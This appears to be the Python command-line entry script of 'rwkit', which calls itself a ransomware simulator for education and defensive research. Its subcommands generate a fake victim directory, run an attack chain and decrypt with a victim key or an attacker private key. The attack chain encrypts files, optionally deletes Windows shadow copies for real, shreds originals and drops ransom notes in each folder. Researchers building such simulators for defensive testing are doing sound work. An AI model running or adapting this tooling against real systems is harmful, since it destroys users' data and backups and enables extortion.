#!/usr/bin/env python3
"""
run.py —— rwkit 勒索模拟器命令行入口

用法示例：

    # 生成测试目录（含若干可加密文件）
    python run.py demo --out examples/victim

    # 攻击：加密 + 删卷影(dry-run) + 写赎金信
    python run.py attack examples/victim

    # 攻击（真正删卷影 + 覆写原文件 + 每目录写赎金信 + 详细输出）
    python run.py attack examples/victim --apply-shadow --shred --note-recursive -v

    # 解密恢复（用 victim.key）
    python run.py decrypt examples/victim --key examples/victim/victim.key

    # 解密恢复（dry-run 只验证不落盘）
    python run.py decrypt examples/victim --key examples/victim/victim.key --dry-run

    # 用攻击者私钥解密（真实"付款后"路径）
    python run.py decrypt examples/victim --attacker-key examples/victim/attacker_private.pem
"""

from __future__ import annotations

import argparse
import os
import sys

from rwkit.master import Simulator, KEYFILE_NAME
from rwkit.crypto_engine import MalwareKeyError


def cmd_demo(args):
    """生成一个含多种文件的演示目录。"""
    import base64
    out = args.out
    os.makedirs(out, exist_ok=True)
    samples = {
        "report.docx": b"PK\x03\x04" + os.urandom(1024) + b"confidential quarterly report",
        "financials.xlsx": b"PK\x03\x04" + os.urandom(2048) + b"revenue=1000000",
        "photo.jpg": b"\xff\xd8\xff\xe0" + os.urandom(4096),
        "notes.txt": b"meeting notes: discuss merger on Friday",
        "data.db": b"SQLite format 3\x00" + os.urandom(3072),
        "archive.zip": b"PK\x03\x04" + os.urandom(1536),
        "config.json": b'{"api_key": "sk-test-1234567890", "debug": false}',
        "private.pem": (b"-----BEGIN PRIVATE KEY-----\n"
                        + base64.b64encode(os.urandom(96))
                        + b"\n-----END PRIVATE KEY-----\n"),
        "secret.env": b"DATABASE_URL=postgres://admin:hunter2@db:5432/app",
        "code.py": b"def main():\n    print('hello')\n",
    }
    # 子目录
    os.makedirs(os.path.join(out, "subdir", "nested"), exist_ok=True)
    samples["subdir/customer_list.csv"] = b"id,name,email\n1,Alice,alice@example.com\n"
    samples["subdir/nested/passwords.txt"] = b"admin:supersecret123\nroot:toor\n"

    for name, content in samples.items():
        path = os.path.join(out, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as fh:
            fh.write(content)
    print(f"[*] 演示目录已生成：{out}")
    print(f"    含 {len(samples)} 个文件（文档/图片/数据库/私钥/配置等）")
    return 0


def _build_sim(args) -> Simulator:
    return Simulator(
        args.target,
        threads=getattr(args, "threads", 8),
        shred=getattr(args, "shred", False),
        dry_run_shadow=not getattr(args, "apply_shadow", False),
        verbose=getattr(args, "verbose", False),
        max_size=getattr(args, "max_size", 0),
    )


def cmd_attack(args) -> int:
    sim = _build_sim(args)
    print(f"[*] 目标目录：{sim.target_dir}")
    if not os.path.isdir(sim.target_dir):
        print(f"[!] 目录不存在: {sim.target_dir}", file=sys.stderr)
        return 2
    report = sim.run_attack(note_recursive=args.note_recursive)

    print("\n========== 攻击完成 ==========")
    print(f"受害者 ID   : {report.victim_id}")
    print(f"密钥文件     : {report.keyfile_path}")
    print(f"master key   : {report.master_key_hex}")
    if report.encryption:
        e = report.encryption
        print(f"加密结果     : 成功 {e.encrypted} / 跳过 {e.skipped} / 失败 {e.failed}"
              f"（{e.total_bytes} 字节）")
    if report.shadow:
        print(f"卷影副本     : {'已执行' if report.shadow.executed else '未执行'}"
              f"{'（dry-run）' if report.shadow.dry_run else ''}")
    print(f"赎金信       : {len(report.notes)} 个文件")
    if report.encryption and report.encryption.errors:
        print("\n失败详情：")
        for err in report.encryption.errors[:20]:
            print(f"  - {err}")
    return 0


def cmd_decrypt(args) -> int:
    sim = _build_sim(args)
    if not os.path.isdir(sim.target_dir):
        print(f"[!] 目录不存在: {sim.target_dir}", file=sys.stderr)
        return 2

    try:
        if args.attacker_key:
            if not os.path.exists(args.attacker_key):
                print(f"[!] 私钥文件不存在: {args.attacker_key}", file=sys.stderr)
                return 2
            with open(args.attacker_key, "rb") as fh:
                priv = fh.read()
            stats = sim.decrypt_with_attacker_key(priv, args.key, dry_run=args.dry_run)
        else:
            key = args.key or os.path.join(sim.target_dir, KEYFILE_NAME)
            stats = sim.run_decrypt(keyfile_path=key, dry_run=args.dry_run)
    except MalwareKeyError as exc:
        print(f"[!] 解密失败: {exc}", file=sys.stderr)
        return 1

    print("\n========== 解密完成 ==========")
    print(f"结果：解密 {stats.decrypted} / 跳过 {stats.skipped} / 失败 {stats.failed}"
          f"（{stats.total_bytes} 字节）")
    if stats.errors:
        print("失败详情：")
        for err in stats.errors[:20]:
            print(f"  - {err}")
    return 0


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        prog="rwkit",
        description="勒索软件模拟器（教育 / 防御研究用途）",
    )
    sub = ap.add_subparsers(dest="cmd", required=True)

    # demo
    p_demo = sub.add_parser("demo", help="生成演示目标目录")
    p_demo.add_argument("--out", default="examples/victim", help="输出目录")
    p_demo.set_defaults(func=cmd_demo)

    # attack
    p_attack = sub.add_parser("attack", help="执行加密攻击链")
    p_attack.add_argument("target", help="目标目录")
    p_attack.add_argument("--threads", type=int, default=8, help="并发线程数")
    p_attack.add_argument("--shred", action="store_true", help="删除原文件前先覆写")
    p_attack.add_argument("--apply-shadow", action="store_true",
                          help="真正删除卷影副本（默认 dry-run）")
    p_attack.add_argument("--note-recursive", action="store_true",
                          help="在每个子目录都写赎金信")
    p_attack.add_argument("--max-size", type=int, default=0,
                          help="单文件大小上限（字节，0=不限）")
    p_attack.add_argument("-v", "--verbose", action="store_true")
    p_attack.set_defaults(func=cmd_attack)

    # decrypt
    p_dec = sub.add_parser("decrypt", help="解密恢复")
    p_dec.add_argument("target", help="目标目录")
    p_dec.add_argument("--key", help="victim.key 路径（默认取目标目录下）")
    p_dec.add_argument("--attacker-key", help="攻击者私钥路径（解封 master key）")
    p_dec.add_argument("--dry-run", action="store_true", help="只验证不解密")
    p_dec.add_argument("--threads", type=int, default=8)
    p_dec.add_argument("-v", "--verbose", action="store_true")
    p_dec.set_defaults(func=cmd_decrypt)

    args = ap.parse_args(argv)
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
